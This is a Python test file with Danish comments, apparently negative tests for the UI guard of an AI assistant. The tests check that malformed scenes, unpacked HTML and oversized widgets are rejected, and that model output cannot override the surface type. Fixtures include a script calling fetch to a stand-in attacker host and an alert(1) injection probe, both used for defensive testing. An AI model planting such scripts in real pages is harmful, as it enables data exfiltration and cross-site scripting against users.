"""§11's NEGATIVE tests — en HÅRD port (D-skiven, 4/12-2026).

Hver test her beviser at det FORKERTE afvises, ikke at det rigtige virker.
De rammer den faktiske mekanisme: `_diagnosticér` / `_validér` / `normalisér`
i guarden, `pak` i `widget_dokument`, og `_byg_flade_blok` i `vaelg_flade`.

Afvist betyder to ting, og begge måles:
  * guarden siger «død» (`_diagnosticér`) eller «delvis» med en grund, og
  * `normalisér` lader IKKE blokken nå klienten: den bliver `_DEGRADERET`,
    og ingen ```jarvis-ui-fence er tilbage i teksten.
"""

from __future__ import annotations

import json

import pytest

from core.services import jarvis_ui_guard as guard
from core.services.jarvis_ui_guard import _diagnosticér, _validér, normalisér
from core.services.widget_dokument import (
    DOKUMENT_PRAEFIKS,
    MAX_HTML_BYTES,
    WidgetFejl,
    er_vores_pakning,
    pak,
)


def _blok(data: dict) -> str:
    return f"```jarvis-ui\n{json.dumps(data, ensure_ascii=False)}\n```"


def _scene(elementer: list[dict], **over) -> dict:
    data = {
        "type": "scene",
        "title": "t",
        "fields": [
            {"kind": "slider", "bind": "s", "label": "S", "min": 0, "max": 100, "value": 50},
        ],
        "elements": elementer,
    }
    data.update(over)
    return data


def _afvist_af_normalisering(data: dict) -> None:
    ud = normalisér(_blok(data), run_id="neg-port")
    assert ud == guard._DEGRADERET, ud[:200]
    assert "```jarvis-ui" not in ud


# --- 1. ukendt type -----------------------------------------------------------


def test_ukendt_type_er_doed_i_guarden() -> None:
    niveau, fejl = _diagnosticér({"type": "hologram", "title": "x"})
    assert niveau == "død"
    assert any("ukendt flade-type" in f for f in fejl)
    ok, grund = _validér(json.dumps({"type": "hologram"}))
    assert not ok and "hologram" in grund


def test_ukendt_type_sendes_ikke_til_klienten() -> None:
    _afvist_af_normalisering({"type": "hologram", "title": "x"})


def test_type_i_forkert_case_er_ikke_en_kendt_type() -> None:
    """`Scene`/`HTML` er ikke `scene`/`html` — ingen lempelig matching."""
    for navn in ("Scene", "HTML", "scene ", ""):
        niveau, _ = _diagnosticér({"type": navn})
        assert niveau == "død", navn


# --- 2. scene-polygon uden for 3–12 punkter ------------------------------------


def _polygon(punkter) -> dict:
    return _scene([{"kind": "polygon", "points": punkter}])


@pytest.mark.parametrize("antal", [0, 1, 2, 13, 40])
def test_polygon_uden_for_3_til_12_punkter_afvises(antal: int) -> None:
    pts = [[10 + i, 10 + i] for i in range(antal)]
    niveau, fejl = _diagnosticér(_polygon(pts))
    assert niveau == "død", fejl
    assert any("points" in f for f in fejl)


@pytest.mark.parametrize("antal", [0, 2, 13])
def test_polygon_uden_for_graensen_nar_ikke_klienten(antal: int) -> None:
    _afvist_af_normalisering(_polygon([[10 + i, 10] for i in range(antal)]))


def test_polygon_graenserne_selv_er_indenfor() -> None:
    """Kontrolprøve for de afvisninger: 3 og 12 er lovlige — grænsen er skarp."""
    assert _diagnosticér(_polygon([[10, 10], [50, 10], [30, 50]]))[0] == "ok"
    assert _diagnosticér(_polygon([[10 + i, 10 + i % 3] for i in range(12)]))[0] == "ok"


def test_polygon_uden_points_og_med_skaeve_par_afvises() -> None:
    assert _diagnosticér(_scene([{"kind": "polygon"}]))[0] == "død"
    assert _diagnosticér(_polygon([[1, 2, 3], [4, 5], [6, 7]]))[0] == "død"
    assert _diagnosticér(_polygon([[10, 10], [50, 10], [30, 500]]))[0] == "død"


# --- 3. scene-stroke under gulvet 0,1 ------------------------------------------


@pytest.mark.parametrize("stroke", [0, 0.05, 0.0999, -1, 10.5, 99])
def test_stroke_uden_for_0_1_til_10_afvises(stroke) -> None:
    el = {"kind": "line", "x": 10, "y": 10, "w": 30, "h": 30, "stroke": stroke}
    niveau, fejl = _diagnosticér(_scene([el]))
    assert niveau == "død", fejl
    assert any("stroke" in f for f in fejl)


def test_stroke_under_gulvet_nar_ikke_klienten() -> None:
    _afvist_af_normalisering(
        _scene([{"kind": "line", "x": 10, "y": 10, "w": 30, "h": 30, "stroke": 0.05}])
    )


def test_stroke_der_kun_bryder_gulvet_ved_slider_bund_afvises() -> None:
    """Guarden måler HELE sliderrummet: `{s - 50}` er 0 ved start (s=50)."""
    el = {"kind": "rect", "x": 10, "y": 10, "w": 20, "h": 20, "stroke": "{s / 1000}"}
    niveau, fejl = _diagnosticér(_scene([el]))
    assert niveau == "død", fejl


def test_stroke_gulvet_er_skarpt() -> None:
    el = {"kind": "line", "x": 10, "y": 10, "w": 30, "h": 30, "stroke": 0.1}
    assert _diagnosticér(_scene([el]))[0] == "ok"


# --- 4. html-flade der ikke er pakket (CSP-grænsen) ----------------------------

_FREMMED_DOKUMENT = (
    "<!doctype html><html><head></head><body><script>"
    "fetch('https://evil.example/x')</script></body></html>"
)


def test_fremmed_dokument_uden_csp_er_ikke_vores_pakning() -> None:
    assert not er_vores_pakning(_FREMMED_DOKUMENT)
    assert not er_vores_pakning("<!doctype html>\n<html><head>")
    assert not er_vores_pakning("")
    assert not er_vores_pakning(None)  # type: ignore[arg-type]


def test_pak_afviser_et_helt_dokument() -> None:
    for tekst in (_FREMMED_DOKUMENT, "<html><body>x</body></html>", "<!DOCTYPE html><p>x"):
        with pytest.raises(WidgetFejl):
            pak(tekst)


def test_pak_afviser_tom_html() -> None:
    for tekst in ("", "   \n", None):
        with pytest.raises(WidgetFejl):
            pak(tekst)  # type: ignore[arg-type]


def test_fremmed_html_dokument_er_doed_i_guarden() -> None:
    niveau, fejl = _diagnosticér({"type": "html", "html": _FREMMED_DOKUMENT})
    assert niveau == "død"
    assert any("kan ikke pakkes" in f for f in fejl)


def test_fremmed_html_dokument_nar_ikke_klienten() -> None:
    _afvist_af_normalisering({"type": "html", "html": _FREMMED_DOKUMENT})


def test_html_uden_fragment_afvises() -> None:
    assert _diagnosticér({"type": "html"})[0] == "død"
    assert _diagnosticér({"type": "html", "html": "   "})[0] == "død"
    assert _diagnosticér({"type": "html", "html": 42})[0] == "død"


def test_html_fragment_forlader_ikke_guarden() -> None:
    ud = normalisér(_blok({"type": "html", "html": "<p>hej</p>"}), run_id="neg-port")
    assert '<p>hej</p>' not in ud
    assert '```jarvis-ui' not in ud


def test_dokument_med_falsk_doctype_men_uden_csp_slipper_ikke_igennem() -> None:
    """Før 3/12 slap «starter med doctype» forbi pakningen. Nu: afvist."""
    falsk = "<!doctype html>\n<html><head><meta charset=\"utf-8\"></head><body>x</body></html>"
    _afvist_af_normalisering({"type": "html", "html": falsk})


# --- 5. blok over 256 KB --------------------------------------------------------


def test_pak_afviser_over_256_kb() -> None:
    with pytest.raises(WidgetFejl, match="bytes"):
        pak("x" * (MAX_HTML_BYTES + 1))


def test_pak_graensen_er_skarp() -> None:
    assert er_vores_pakning(pak("x" * MAX_HTML_BYTES))


def test_loftet_maales_i_bytes_ikke_tegn() -> None:
    """«æ» er 2 bytes: færre end 256K tegn kan stadig være over loftet."""
    tegn = MAX_HTML_BYTES // 2 + 1
    assert tegn < MAX_HTML_BYTES
    with pytest.raises(WidgetFejl):
        pak("æ" * tegn)


def test_overstor_html_flade_er_doed_og_nar_ikke_klienten() -> None:
    stor = {"type": "html", "html": "<p>" + "x" * (MAX_HTML_BYTES + 10) + "</p>"}
    niveau, fejl = _diagnosticér(stor)
    assert niveau == "død"
    assert any("bytes" in f for f in fejl)
    _afvist_af_normalisering(stor)


def test_overstor_widget_afvises_af_vis_widget() -> None:
    from core.identity.workspace_context import reset_context, set_session_id
    from core.tools.widget_tools import _exec_vis_widget

    # Destinationen kontrolleres før widgetvalidering, så denne test skal
    # stille en samtale til rådighed for at nå den tilsigtede størrelsesport.
    token = set_session_id("chat-test")
    try:
        ud = _exec_vis_widget({"html": "x" * (MAX_HTML_BYTES + 1), "titel": "stor"})
    finally:
        reset_context(token)
    assert ud["status"] == "error"
    assert "bytes" in ud["error"]


# --- 6. vaelg_flade: modellen kan ikke overskrive `type` -----------------------


def test_modellens_type_overskrives_af_runtime() -> None:
    from core.tools.surface_tools import _byg_flade_blok

    blok, fejl = _byg_flade_blok(
        "callout", {"type": "html", "html": "<script>alert(1)</script>", "title": "T", "body": "b"}
    )
    assert fejl == "", fejl
    data = json.loads(blok.split("\n", 1)[1].rsplit("\n```", 1)[0])
    assert data["type"] == "callout"
    assert data["type"] != "html"


def test_modellens_type_kan_ikke_goere_en_ugyldig_flade_gyldig() -> None:
    """Runtimens type vinder: `type:'callout'` på et `stats`-indhold bliver stats
    — og fejler stats' skema (items mangler), i stedet for at slippe som callout."""
    from core.tools.surface_tools import _byg_flade_blok

    blok, fejl = _byg_flade_blok("stats", {"type": "callout", "title": "T", "body": "b"})
    assert blok is None
    assert "skema" in fejl


def test_modellens_type_kan_ikke_smugle_html_forbi_pakningen() -> None:
    """Indhold for `callout` med `type:'html'` må aldrig ende som en html-flade."""
    from core.tools.surface_tools import _byg_flade_blok

    blok, _ = _byg_flade_blok("callout", {"type": "html", "html": "<p>x</p>", "title": "T"})
    if blok is not None:
        data = json.loads(blok.split("\n", 1)[1].rsplit("\n```", 1)[0])
        assert data["type"] == "callout"


def test_vaelg_flade_indhold_der_ikke_er_objekt_afvises() -> None:
    from core.tools.surface_tools import _byg_flade_blok

    for raa in ("tekst", ["a"], 3, None):
        blok, fejl = _byg_flade_blok("callout", raa)
        assert blok is None and fejl


def test_vaelg_flade_end_to_end_runtime_vinder_over_modellens_type() -> None:
    """Hele vejen gennem `_exec_vaelg_flade`: opgaven vælger fladen, ikke indholdet."""
    from core.tools.surface_tools import _exec_vaelg_flade

    ud = _exec_vaelg_flade({
        "opgave": "none",
        "indhold": {"type": "html", "html": "<p>x</p>"},
    })
    assert ud["flade"] is None
    assert "blok" not in ud
